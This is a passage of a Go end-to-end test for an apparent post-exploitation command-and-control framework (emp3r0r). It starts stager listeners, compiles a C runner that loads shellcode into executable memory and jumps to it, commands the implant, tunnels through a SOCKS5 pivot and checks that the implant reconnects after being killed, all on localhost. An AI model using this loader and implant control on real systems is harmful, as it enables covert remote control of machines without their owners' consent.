				logging.Warningf("Stop UDP listener: %v", err)
			}
		}
		go func() {
			if err := listener.UDPListener(payloadPath, stagerPortStr, stagerKey); err != nil {
				logging.Errorf("Stager UDP listener failed: %v", err)
			}
		}()
	case "libssl":
		go func() {
			cert, err := tls.LoadX509KeyPair(transport.ServerCrtFile, transport.ServerKeyFile)
			if err != nil {
				logging.Errorf("Stager listener: failed to load TLS keypair: %v", err)
				return
			}
			tlsCfg := &tls.Config{Certificates: []tls.Certificate{cert}, MinVersion: tls.VersionTLS12}
			if err := listener.HTTPListenerTLS(payloadPath, stagerPortStr, stagerKey, tlsCfg); err != nil {
				logging.Errorf("Stager TLS listener failed: %v", err)
			}
		}()
	default:
		go func() {
			if err := listener.HTTPListener(payloadPath, stagerPortStr, stagerKey); err != nil {
				logging.Errorf("Stager listener failed: %v", err)
			}
		}()
	}

	if opts.transport == "udp" {
		// A UDP dial does not prove that the listener has bound its socket;
		// the stager retries its hello packet, but give the goroutine a moment
		// to register first so the first attempt normally succeeds.
		time.Sleep(300 * time.Millisecond)
	} else {
		listenerReady := false
		for range 100 {
			conn, err := net.Dial("tcp", fmt.Sprintf("127.0.0.1:%s", stagerPortStr))
			if err == nil {
				conn.Close()
				listenerReady = true
				break
			}
			time.Sleep(500 * time.Millisecond)
		}
		if !listenerReady {
			t.Fatalf("Stager listener failed to start on port %s", stagerPortStr)
		}
	}
	defer stopListener()

	// -----------------------------------------------------------------------
	// 9. Build a launcher for the selected format.
	//
	// raw/packed are flat shellcode with _start at offset 0, so a thin C runner
	// mmaps and jumps to them. The executable is a normal ELF and runs directly.
	// The .so exports main and is loaded with dlopen.
	// -----------------------------------------------------------------------
	runnerSrc := filepath.Join(tmpDir, "stager_runner.c")
	runnerBin := filepath.Join(tmpDir, "stager_runner")
	runnerCode := "#define _GNU_SOURCE\n" +
		"#include <stdio.h>\n" +
		"#include <stdlib.h>\n" +
		"#include <sys/mman.h>\n" +
		"#include <unistd.h>\n" +
		"#include <fcntl.h>\n" +
		"int main(int argc, char **argv) {\n" +
		"    if (argc < 2) { fprintf(stderr, \"Usage: %s <stager.bin>\\n\", argv[0]); return 1; }\n" +
		"    int fd = open(argv[1], O_RDONLY);\n" +
		"    if (fd < 0) { perror(\"open\"); return 1; }\n" +
		"    long size = lseek(fd, 0, SEEK_END); lseek(fd, 0, SEEK_SET);\n" +
		"    fprintf(stderr, \"[runner] stager artifact: %ld bytes\\n\", size);\n" +
		"    void *buf = mmap(NULL, (size_t)size, PROT_READ|PROT_WRITE|PROT_EXEC,\n" +
		"                     MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);\n" +
		"    if (buf == (void*)-1) { perror(\"mmap\"); close(fd); return 1; }\n" +
		"    if (read(fd, buf, (size_t)size) != size) { perror(\"read\"); return 1; }\n" +
		"    close(fd);\n" +
		"    fprintf(stderr, \"[runner] jumping to %p\\n\", buf); fflush(stderr);\n" +
		"    ((void(*)(void))buf)();\n" +
		"    return 0;\n" +
		"}\n"
	switch opts.format {
	case "executable", "elf":
		// Self-contained ELF: run it directly. startRunnerAndWaitCheckin passes
		// the artifact path as argv[1], which the stager ignores.
		runnerBin = stagerArtifact
	case "so", "shared":
		soRunnerSrc := filepath.Join(tmpDir, "stager_so_runner.c")
		soRunnerCode := "#define _GNU_SOURCE\n" +
			"#include <stdio.h>\n" +
			"#include <dlfcn.h>\n" +
			"int main(int argc, char **argv) {\n" +
			"    if (argc < 2) { fprintf(stderr, \"Usage: %s <stager.so>\\n\", argv[0]); return 1; }\n" +
			"    void *h = dlopen(argv[1], RTLD_NOW);\n" +
			"    if (!h) { fprintf(stderr, \"dlopen: %s\\n\", dlerror()); return 1; }\n" +
			"    int (*entry)(void) = (int (*)(void))dlsym(h, \"main\");\n" +
			"    if (!entry) { fprintf(stderr, \"dlsym(main): %s\\n\", dlerror()); return 1; }\n" +
			"    return entry();\n" +
			"}\n"
		if err := os.WriteFile(soRunnerSrc, []byte(soRunnerCode), 0o644); err != nil {
			t.Fatalf("Failed to write .so runner source: %v", err)
		}
		if out, err := exec.Command("gcc", "-rdynamic", "-o", runnerBin, soRunnerSrc, "-ldl").CombinedOutput(); err != nil {
			t.Fatalf("Failed to build .so runner: %v\nOutput: %s", err, string(out))
		}
	default:
		if err := os.WriteFile(runnerSrc, []byte(runnerCode), 0o644); err != nil {
			t.Fatalf("Failed to write runner source: %v", err)
		}
		if out, err := exec.Command("gcc", "-rdynamic", "-o", runnerBin, runnerSrc, "-ldl").CombinedOutput(); err != nil {
			t.Fatalf("Failed to build stager runner: %v\nOutput: %s", err, string(out))
		}
	}

	// -----------------------------------------------------------------------
	// 10. Launch the runner and wait for agent check-in.
	// -----------------------------------------------------------------------
	cmdRunner, agent, stdout, stderr, doneChan := startRunnerAndWaitCheckin(t, runnerBin, stagerArtifact, tmpDir, agentUUID, rebuildStager)
	defer func() { _ = cmdRunner.Process.Kill() }()

	// -----------------------------------------------------------------------
	// 11. Verify command execution.
	// -----------------------------------------------------------------------
	logging.Infof("Verifying command execution...")
	// `ls` on the Go agent takes --dst. List a known directory and require the
	// probe file in the output, so an error string cannot pass as a listing.
	probeDir := filepath.Join(tmpDir, "ls-probe")
	if err := os.MkdirAll(probeDir, 0o755); err != nil {
		t.Fatalf("create ls probe dir: %v", err)
	}
	probeName := "emp3r0r-e2e-probe"
	if err := os.WriteFile(filepath.Join(probeDir, probeName), []byte("probe\n"), 0o644); err != nil {
		t.Fatalf("write ls probe file: %v", err)
	}
	lsCmd := fmt.Sprintf("ls --dst %s", strconv.Quote(probeDir))
	job := jobs.CreateJob(lsCmd, "command", agent.Tag)
	cmdID := job.ID
	live.CmdTime.Store(cmdID, time.Now())
	if err = agents.SendCmd(lsCmd, cmdID, agent); err != nil {
		t.Fatalf("Failed to send command to agent: %v", err)
	}
	logging.Infof("Sent %q command to agent %s", lsCmd, agent.Tag)

	outputReceived := false
	for range 20 {
		if rec, ok := live.LookupAgent(agent.UUID); ok {
			if rec.Control == nil || rec.Control.Conn == nil {
				t.Fatalf("Agent disconnected while waiting for command output!")
			}
		}
		if res, ok := live.CmdResults.Load(cmdID); ok {
			output := res.(string)
			if strings.Contains(output, probeName) {
				outputReceived = true
				logging.Successf("Command output received: %s", output)
				break
			}
		}
		time.Sleep(1 * time.Second)
	}
	if !outputReceived {
		t.Fatalf("ls %s did not list %s in the agent output", probeDir, probeName)
	}
	logging.Println("Command output verification passed.")

	// -----------------------------------------------------------------------
	// 11b. SOCKS5 pivot: the C2 listener relays a real connection through this
	//      Go agent's built-in !proxy_start relay. `socks_start` is the same
	//      operator command a C agent pivot uses, so this guards the shared
	//      listener and relay from regressing.
	// -----------------------------------------------------------------------
	if opts.pivot {
		t.Run("socks5-pivot", func(t *testing.T) {
			echoAddr := startEchoServer(t)
			pivotPort := freeTCPPort(t)
			startPivotListener(t, agent.Tag, pivotPort, doneChan, stdout)
			t.Cleanup(func() { _ = server.StopSocks5Proxy(pivotPort, "") })

			conn := socks5Connect(t, pivotPort, echoAddr, doneChan, stdout)
			defer func() { _ = conn.Close() }()

			payload := make([]byte, 8<<10)
			if _, err := rand.Read(payload); err != nil {
				t.Fatalf("generate pivot payload: %v", err)
			}
			if err := conn.SetDeadline(time.Now().Add(60 * time.Second)); err != nil {
				t.Fatalf("set pivot deadline: %v", err)
			}
			if _, err := conn.Write(payload); err != nil {
				t.Fatalf("write through the pivot: %v", err)
			}
			got := make([]byte, len(payload))
			if _, err := io.ReadFull(conn, got); err != nil {
				t.Fatalf("read through the pivot: %v", err)
			}
			if !bytes.Equal(payload, got) {
				t.Fatalf("pivot echoed %d bytes, %d differ", len(got), countDiff(payload, got))
			}
			logging.Successf("SOCKS5 pivot: %d bytes round-tripped through the Go agent", len(got))
		})
	}

	// -----------------------------------------------------------------------
	// 12. Restart / reconnection test.
	//
	// With the malasada pipeline the agent runs in-process inside the runner
	// (no separate child process).  We attempt to find a child PID; if none is
	// found we skip the kill-and-reconnect sub-test but still verify the runner
	// is alive.
	// -----------------------------------------------------------------------
	logging.Infof("Testing restart/reconnection...")
	runnerPid := cmdRunner.Process.Pid
	entries, err := os.ReadDir("/proc")
	if err != nil {
		t.Fatalf("Failed to read /proc: %v", err)
	}
	childPid := 0
	for _, entry := range entries {
		if !entry.IsDir() {
			continue
		}
		isNum := true
		for _, r := range entry.Name() {
			if r < '0' || r > '9' {
				isNum = false
				break
			}
		}
		if !isNum {
			continue
		}
		pid, _ := strconv.Atoi(entry.Name())
		data, err := os.ReadFile(fmt.Sprintf("/proc/%d/stat", pid))
		if err != nil {
			continue
		}
		lp := bytes.LastIndexByte(data, ')')
		if lp < 0 || lp+2 >= len(data) {
			continue
		}
		fields := strings.Fields(string(data[lp+2:]))
		if len(fields) < 2 {
			continue
		}
		if ppid, _ := strconv.Atoi(fields[1]); ppid == runnerPid {
			childPid = pid
			break
		}
	}

	if childPid == 0 {
		logging.Warningf("No child process under runner PID %d — skipping kill-reconnect sub-test (agent runs in-process with malasada)", runnerPid)
	} else {
		logging.Infof("Killing agent process %d...", childPid)
		syscall.Kill(childPid, syscall.SIGKILL)

		var oldConn net.Conn
		if rec, ok := live.LookupAgent(agent.UUID); ok && rec.Control != nil {
			oldConn = rec.Control.Conn
		}
		startRestart := time.Now()
		reconnected := false
		lastCleanup := time.Time{}
		cleanupByUUID := func(u string) {
			rec, ok := live.LookupAgent(u)
			if !ok {
				return
			}
			if rec.Control != nil {
				if rec.Control.Cancel != nil {
					rec.Control.Cancel()
				}
				if rec.Control.Conn != nil {
					rec.Control.Conn.Close()
				}
			}
			live.ForgetAgent(u)
		}
		for time.Since(startRestart) < 30*time.Second {
			if k, v, found := agents.RuntimeControlByUUID(agent.UUID); found {
				newConn := v != nil && v.Conn != nil && (oldConn == nil || v.Conn != oldConn)
				fresh := !k.LastSeen.IsZero() && !k.LastSeen.Before(startRestart)
				newPID := k.Process != nil && k.Process.PID != childPid
				if newConn || fresh || newPID {
					reconnected = true
				}
			}
			if reconnected {
				logging.Successf("Agent reconnected after kill.")
				break
			}
			if mode == "http_poll" && time.Since(startRestart) > 1*time.Second &&
				(lastCleanup.IsZero() || time.Since(lastCleanup) >= 5*time.Second) {
				agents.EndSession(agent.UUID)
				cleanupByUUID(agent.UUID)
				lastCleanup = time.Now()
			}
			time.Sleep(500 * time.Millisecond)
		}
		if !reconnected {
			t.Fatalf("Agent failed to reconnect after kill")
		}
	}

	// -----------------------------------------------------------------------
	// Final: verify runner is still alive.
	// -----------------------------------------------------------------------
	select {
	case err := <-doneChan:
		logging.Debugf("Runner Stdout:\n%s", stdout.String())
		logging.Debugf("Runner Stderr:\n%s", stderr.String())
		t.Fatalf("Stager runner process died unexpectedly: %v", err)
	default:
		logging.Println("Stager runner still running — test passed.")
	}

	logging.Successf("runAgentEndToEndLifecycle PASSED (format=%s unpacker=%s mode=%s transport=%s)",
		opts.format, opts.unpacker, mode, opts.transport)
}
